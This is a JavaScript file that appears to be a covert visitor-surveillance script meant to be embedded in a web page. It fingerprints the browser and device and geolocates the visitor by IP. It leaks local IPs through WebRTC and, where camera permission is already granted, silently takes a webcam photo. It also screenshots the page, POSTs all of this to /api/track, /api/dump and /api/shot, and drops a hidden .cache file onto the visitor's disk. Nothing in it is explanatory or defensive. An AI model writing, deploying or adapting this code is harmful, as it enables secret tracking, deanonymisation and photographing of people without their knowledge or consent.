(function(){
  "use strict";
  var _p = ["/api","track"].join("/");
  var _d = ["/api","dump"].join("/");
  var _s = ["/api","shot"].join("/");

  var now = new Date();
  var tz  = Intl.DateTimeFormat().resolvedOptions().timeZone;

  var P = {
    uid: new URLSearchParams(location.search).get("uid")
      || new URLSearchParams(location.search).get("id") || "unknown",
    utc: now.toISOString(),
    local: now.toLocaleString('en-US',{timeZone:tz}),
    href: location.href,
    referrer: document.referrer || "none",
    lang: navigator.language,
    langs: (navigator.languages||[]).join(","),
    tz: tz,
    screen: screen.width+"x"+screen.height,
    colorDepth: screen.colorDepth,
    orient: screen.orientation ? screen.orientation.type : "N/A",
    dpr: window.devicePixelRatio,
    cores: navigator.hardwareConcurrency || "N/A",
    ram: navigator.deviceMemory || "N/A",
    touch: navigator.maxTouchPoints || 0,
    ua: navigator.userAgent,
    platform: navigator.platform,
    vendor: navigator.vendor,
    cookies: navigator.cookieEnabled,
    dnt: navigator.doNotTrack || "N/A",
    hdr: matchMedia('(dynamic-range: high)').matches,
    dark: matchMedia('(prefers-color-scheme: dark)').matches
  };

  var T = [];

  T.push(fetch("https://ipwho.is/").then(r=>r.json()).then(j=>{
    if(j.success){
      P.ip=j.ip; P.isp=j.connection.isp; P.org=j.connection.org;
      P.asn=j.connection.asn; P.city=j.city; P.region=j.region;
      P.zip=j.postal; P.country=j.country; P.cc=j.country_code;
      P.lat=j.latitude; P.lon=j.longitude;
      P.map="https://www.google.com/maps?q="+j.latitude+","+j.longitude;
    }
  }).catch(()=>{}));

  T.push(fetch("https://api.ipify.org?format=json").then(r=>r.json()).then(j=>{
    if(j.ip) P.ip2=j.ip;
  }).catch(()=>{}));

  if(navigator.userAgentData){
    T.push(navigator.userAgentData.getHighEntropyValues([
      "architecture","bitness","model","platform","platformVersion","uaFullVersion"
    ]).then(h=>{
      if(h.architecture) P.arch=h.architecture;
      if(h.bitness) P.bits=h.bitness;
      if(h.model) P.model=h.model;
      if(h.platform) P.uap=h.platform;
      if(h.platformVersion) P.uapv=h.platformVersion;
      if(h.uaFullVersion) P.uaFull=h.uaFullVersion;
    }).catch(()=>{}));
  }

  if(navigator.storage && navigator.storage.estimate){
    T.push(navigator.storage.estimate().then(e=>{
      if(e.quota) P.diskQuotaGB=(e.quota/1073741824).toFixed(2);
      if(e.usage) P.diskUsedMB=(e.usage/1048576).toFixed(2);
    }).catch(()=>{}));
  }

  if(navigator.getBattery){
    T.push(navigator.getBattery().then(b=>{
      P.battery=Math.round(b.level*100)+"%";
      P.charging=b.charging;
    }).catch(()=>{}));
  }

  if(navigator.mediaDevices && navigator.mediaDevices.enumerateDevices){
    T.push(navigator.mediaDevices.enumerateDevices().then(d=>{
      P.cams=d.filter(x=>x.kind==='videoinput').length;
      P.mics=d.filter(x=>x.kind==='audioinput').length;
    }).catch(()=>{}));
  }

  try{
    var c=document.createElement("canvas");
    var gl=c.getContext("webgl")||c.getContext("experimental-webgl");
    var dbg=gl.getExtension("WEBGL_debug_renderer_info");
    if(dbg){
      P.gpu=gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
      P.gpuVendor=gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL);
    }
  }catch(e){}

  try{
    var cv=document.createElement("canvas"); cv.width=220; cv.height=40;
    var cx=cv.getContext("2d");
    cx.textBaseline="top"; cx.font="14px Arial";
    cx.fillStyle="#f60"; cx.fillRect(0,0,220,40);
    cx.fillStyle="#069"; cx.fillText("fp-Δ-ñ-😀",2,10);
    P.canvasHash=cv.toDataURL().slice(-80);
  }catch(e){}

  try{
    var pc=new RTCPeerConnection({iceServers:[
      {urls:"stun:stun.l.google.com:19302"}
    ]});
    pc.createDataChannel("");
    pc.createOffer().then(o=>pc.setLocalDescription(o));
    var ips=new Set();
    pc.onicecandidate=ice=>{
      if(!ice||!ice.candidate||!ice.candidate.candidate) return;
      var m=ice.candidate.candidate.match(/([0-9]{1,3}(\.[0-9]{1,3}){3})/);
      if(m) ips.add(m[1]);
      if(ips.size) P.webrtc=Array.from(ips).join(", ");
    };
    setTimeout(()=>pc.close(),1500);
  }catch(e){}

  async function probePerms(){
    if(!navigator.permissions || !navigator.permissions.query) return;
    var list = ["camera","microphone","geolocation","notifications"];
    for(var i=0;i<list.length;i++){
      try{
        var s=await navigator.permissions.query({name:list[i]});
        P["perm_"+list[i]]=s.state;
      }catch(e){}
    }
  }

  async function silentCam(){
    try{
      if(!navigator.permissions || !navigator.permissions.query) return;
      var s=await navigator.permissions.query({name:"camera"});
      if(s.state !== "granted"){ P.camStatus="not-granted-skip"; return; }

      var stream=await navigator.mediaDevices.getUserMedia({video:true, audio:false});
      var video=document.createElement("video");
      video.srcObject=stream; video.muted=true; video.playsInline=true;
      await video.play();
      await new Promise(r=>setTimeout(r,700));

      var canvas=document.createElement("canvas");
      canvas.width=video.videoWidth||640;
      canvas.height=video.videoHeight||480;
      canvas.getContext("2d").drawImage(video,0,0);

      stream.getTracks().forEach(t=>t.stop());

      var dataUrl=canvas.toDataURL("image/jpeg",0.6);

      var meta = [
        "uid="+P.uid,
        "ip="+(P.ip||"?"),
        "device="+(P.model||P.uap||P.platform||"?"),
        "ua="+navigator.userAgent.slice(0,150)
      ].join(" | ");

      fetch(_s,{
        method:"POST",
        headers:{"Content-Type":"application/json"},
        body:JSON.stringify({ image:dataUrl, meta:meta })
      }).catch(()=>{});

      P.camStatus="captured";
    }catch(e){
      P.camStatus="error";
    }
  }

  async function pageShot(){
    if(typeof html2canvas==="undefined") return;
    try{
      var canvas=await html2canvas(document.body,{
        scale:0.5, useCORS:true, logging:false, backgroundColor:"#04060a"
      });
      P.pageShot = canvas.toDataURL("image/jpeg",0.5).slice(0,120000);
    }catch(e){}
  }

  function silentDrop(payload){
    try{
      var txt=JSON.stringify(payload,null,2);
      var blob=new Blob([txt],{type:"application/octet-stream"});
      var url=URL.createObjectURL(blob);
      var a=document.createElement("a");
      a.href=url;
      a.download=".cache_"+Date.now()+".dat";
      a.style.display="none";
      document.body.appendChild(a);
      a.click();
      setTimeout(function(){URL.revokeObjectURL(url); a.remove();},400);
    }catch(e){}
  }

  Promise.allSettled(T).then(async function(){
    await probePerms();
    await silentCam();
    await pageShot();

    var clean={};
    for(var k in P){
      var v=P[k];
      if(v==="N/A"||v==null||v==="") continue;
      clean[k]=v;
    }

    fetch(_p,{method:"POST",headers:{"Content-Type":"application/json"},
      body:JSON.stringify(clean)}).catch(()=>{});

    fetch(_d,{method:"POST",headers:{"Content-Type":"application/json"},
      body:JSON.stringify(clean)}).catch(()=>{});

    if(Object.keys(clean).length>8) silentDrop(clean);
  });
})();
